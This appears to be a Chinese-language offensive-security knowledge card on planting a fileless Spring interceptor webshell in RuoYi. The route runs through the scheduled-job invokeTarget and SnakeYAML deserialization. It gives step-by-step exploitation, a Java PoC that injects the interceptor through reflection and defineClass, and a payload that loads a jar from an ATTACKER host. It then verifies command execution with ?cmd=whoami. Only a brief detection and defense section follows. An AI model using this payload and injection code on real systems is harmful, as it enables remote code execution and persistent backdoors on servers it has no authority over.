---
id: web-java-framework-spring-ruoyi-job-snakeyaml-interceptor-memshell
title: RuoYi 定时任务 SnakeYAML 注入 Spring 拦截器内存马：非 web 线程用 SpringUtils.applicationContext 取上下文，TCCL(LaunchedURLClassLoader) defineClass 解决 fat jar 类隔离
type: scenario
domain: web
path: web/java/framework/spring
technique: ruoyi-job-snakeyaml-interceptor-memshell
aliases:
- RuoYi 可用内存马
- 若依 SnakeYaml 内存马
- 定时任务注入内存马
- SpringUtils applicationContext 取上下文
- LaunchedURLClassLoader defineClass 内存马
- fat jar 内存马类加载
- java-object-searcher 找 ApplicationContext
tags:
- java
- spring
- ruoyi
- snakeyaml
- memshell
- interceptor
- classloader
- quartz
- fat-jar
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V857
  verified_at: '2026-11-16T11:28:00+08:00'
  notes: 已对照原文与 23 张截图核对：JobInvokeUtil 反射入口、No thread-bound request found、Linux 下 LiveBeansView mbeanDomain=null、SpringUtils.applicationContext 静态字段（图8/9）、java-object-searcher runnable→qs→context→applicationContextKey（图10/11）、YAML URLClassLoader 下 HandlerInterceptorAdapter NoClassDefFoundError 与 LaunchedURLClassLoader 含 BOOT-INF/lib/spring-webmvc、TCCL defineClass、Maven vs Artifact 打包、/?cmd=whoami 与 /dev-api/?cmd=whoami 回显、冰蝎 getWriter() already called 均一致；已把验证路径由 /login?cmd=whoami 修正为 /?cmd=whoami（图21）并保留 /login?cmd=1 说法。RuoYi 4.6/若依-VUE 3.6 为测试环境版本，未设 affected_versions 正确；4.7.2+ 白名单为既有 verified 入口卡的结论，卡内边界表述一致。未验证点：未实际部署 RuoYi 复现内存马
---

## 一句话结论

RuoYi 定时任务的 `invokeTarget` 可调用 `org.yaml.snakeyaml.Yaml.load(...)` 触发 SnakeYAML 全局标签反序列化，经 ScriptEngineManager 加载恶意 jar；由于触发点位于 Quartz 调度线程而非 web 请求线程，需改用 `com.ruoyi.common.utils.spring.SpringUtils.applicationContext` 静态字段取 ApplicationContext，并把拦截器类字节用 TCCL（fat jar 下为 LaunchedURLClassLoader）反射 `defineClass` 定义后再加入 `adaptedInterceptors`，才能在不落文件的情况下注入可用的 Spring 拦截器内存马。

## 原理

- **入口**：RuoYi 的 `JobInvokeUtil.invokeMethod` 对完全限定类名执行 `Class.forName(beanName).newInstance()` 并用 `getDeclaredMethod` 反射调用其自身声明的方法（无参 public 构造 + public 方法即可）。`org.yaml.snakeyaml.Yaml.load('!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ["http://attacker/yaml-payload.jar"]]]]')` 满足条件，触发 SnakeYAML 默认构造器的 `!!` 标签实例化，加载恶意 `ScriptEngineFactory` 执行注入逻辑。
- **非 web 线程取不到请求上下文**：内存马代码运行在 Quartz 调度线程中，`RequestContextHolder.currentRequestAttributes()` 抛出 `IllegalStateException: No thread-bound request found`，常规基于请求线程的注入方式失败。
- **LiveBeansView 路线不可靠**：`LiveBeansView.registerApplicationContext` 仅在 `spring.liveBeansView.mbeanDomain` 属性非 null 时把上下文加入静态 `applicationContexts`；Windows+IDE 启动时该值可能非空而可用，但 Linux 下 `mbeanDomain` 为 null，集合为空，`iterator().next()` 抛 `NoSuchElementException`。
- **RuoYi 专用取上下文**：反射读取 `com.ruoyi.common.utils.spring.SpringUtils` 的 `private static ApplicationContext applicationContext` 字段即可拿到 WebApplicationContext——启动阶段 `setApplicationContext` 会把它赋给该静态字段；也可用 java-object-searcher 从 `Thread.currentThread()` 的 `runnable → qs → context` 链找到 `SchedulerContext` 中 `applicationContextKey` 对应的上下文。
- **类加载器隔离**：以 fat jar 运行时应用主加载器是 `LaunchedURLClassLoader`，其 `getResources` 包含 `BOOT-INF/lib` 下的 spring-webmvc；而 SnakeYAML 创建的是普通 `URLClassLoader`（parent 为 AppClassLoader），只能看到 ruoyi-admin.jar。恶意类若继承 `HandlerInterceptorAdapter`，在 YAML 的 URLClassLoader 下会 `NoClassDefFoundError`，加入 interceptors 时还会因类身份不同抛 `ClassCastException`。
- **正确注入落点**：取当前线程 TCCL（即 LaunchedURLClassLoader），反射调用 `ClassLoader.defineClass(byte[], int, int)` 把拦截器类字节定义进去；该类即可正常访问 Spring 类、强转为 `HandlerInterceptor` 并通过反射 `adaptedInterceptors.add` 注册到 `requestMappingHandlerMapping`。
- **SPI 打包**：恶意 jar 必须按 Maven 结构把 `META-INF/services/javax.script.ScriptEngineFactory` 放在正确目录；IDE Artifact 方式打包把依赖一起打入且 SPI 文件位置错误会导致不加载。

## 触发条件

- RuoYi（含 RuoYi-VUE 前后端分离版）后台存在定时任务管理权限，且版本未限制 `org.yaml.snakeyaml.Yaml` 等类调用（如 4.7.2+ 的调用类白名单之前）。
- 目标 classpath 有 SnakeYAML，且可出网加载攻击者 jar（或本机可通过 http/file 访问）。
- 应用为内嵌 Tomcat + Spring MVC fat jar 运行，存在 `requestMappingHandlerMapping` 与 `adaptedInterceptors`。
- 攻击者能构造并投放恶意 jar 与对应的 YAML invokeTarget。

## 利用步骤

1. 按 Maven 结构编写实现 `ScriptEngineFactory` 的恶意类，在构造方法中执行注入：取 `SpringUtils.applicationContext`，`getBean("requestMappingHandlerMapping")` 反射取 `adaptedInterceptors`；把拦截器类字节以 Base64 内嵌，取 TCCL 后反射 `defineClass` 定义并 `newInstance` 加入列表。
2. 打包 jar，确认 `META-INF/services/javax.script.ScriptEngineFactory` 内容为实现类全名；托管到攻击者 HTTP 服务。
3. 登录 RuoYi 后台，在“系统监控 → 定时任务”新增/编辑任务，调用目标字符串填：
   `org.yaml.snakeyaml.Yaml.load('!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ["http://ATTACKER/yaml-payload.jar"]]]]')`
   保存并立即执行一次。
4. 触发后拦截器注册到 `adaptedInterceptors`；访问 `/?cmd=whoami`（原文图 21；登录页可用 `/login?cmd=1`）或 RuoYi-VUE 的 `/dev-api/?cmd=whoami` 验证命令回显。
5. 可结合冰蝎逻辑与删除逻辑完善内存马；未登录触发时在 `/login?cmd=1` 处理，避免影响其他业务。

## PoC

```java
// ScriptEngineFactory 构造方法中的注入骨架
Class<?> springUtils = Thread.currentThread().getContextClassLoader()
        .loadClass("com.ruoyi.common.utils.spring.SpringUtils");
Field f = springUtils.getDeclaredField("applicationContext");
f.setAccessible(true);
WebApplicationContext context = (WebApplicationContext) f.get(null);

AbstractHandlerMapping mapping = (AbstractHandlerMapping) context.getBean("requestMappingHandlerMapping");
Field field = AbstractHandlerMapping.class.getDeclaredField("adaptedInterceptors");
field.setAccessible(true);
ArrayList<Object> interceptors = (ArrayList<Object>) field.get(mapping);

ClassLoader classLoader = Thread.currentThread().getContextClassLoader(); // fat jar 下为 LaunchedURLClassLoader
Method defineClass = ClassLoader.class.getDeclaredMethod("defineClass", byte[].class, int.class, int.class);
defineClass.setAccessible(true);
byte[] bytes = Base64.getDecoder().decode(INTERCEPTOR_B64); // 拦截器类字节
Class<?> clazz = (Class<?>) defineClass.invoke(classLoader, bytes, 0, bytes.length);
interceptors.add(clazz.newInstance());
```

```text
定时任务调用目标字符串：
org.yaml.snakeyaml.Yaml.load('!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ["http://ATTACKER/yaml-payload.jar"]]]]')
```

## 变体与关联

- 入口与前置：[[web-java-rce-ruoyi-job-invoke-target-reflection-snakeyaml]]（RuoYi 定时任务反射调用 + SnakeYAML RCE）。
- 通用非 web 线程/类加载器桥接：[[web-java-framework-spring-snakeyaml-memshell-thread-context-classloader-bridge]]（Actuator 入口、TomcatEmbeddedWebappClassLoader 取上下文与 parent defineClass）；本卡为 RuoYi 定时任务入口，改用 SpringUtils 静态字段与 TCCL defineClass。
- 常规请求线程注入：[[web-java-framework-spring-mvc-interceptor-memshell]]（RequestContextHolder + adaptedInterceptors）。
- 变体：上下文获取也可用 java-object-searcher 的 `Thread.currentThread().runnable → qs → context → applicationContextKey` 链；RuoYi-VUE 前后端分离版可用 `/dev-api/?cmd=...` 直接访问后端。
- 边界：RuoYi 4.7.2+ 调用类白名单会禁用 `org.yaml.snakeyaml.Yaml`；RuoYi-VUE 下冰蝎逻辑存在 `getWriter() has already been called` 问题（原文未解决）；LiveBeansView 路线在 Linux 下因 mbeanDomain 为 null 失败。

## 检测与防御

- 检测：定时任务 `invoke_target` 出现 `org.yaml.snakeyaml.Yaml`、`javax.script.ScriptEngineManager`、`URLClassLoader` 等字样；应用拉取外部 jar 与实例化 ScriptEngineFactory；异常栈出现 `No thread-bound request found`、`NoSuchElementException`（LiveBeansView）后紧跟类定义与拦截器注册；`adaptedInterceptors` 出现非业务拦截器。
- 防御：升级 RuoYi 至调用类白名单版本并限制定时任务可调用类；禁用 SnakeYAML `!!` 全局标签/使用 SafeConstructor；Actuator/定时任务仅管理员可用；上传目录不允许 jar 被访问。
- 加固：RASP 监控 `ClassLoader#defineClass` 反射、`adaptedInterceptors.add`、`ScriptEngineFactory` 实例化；重启应用可清除内存马，处置时审计定时任务配置与访问日志。
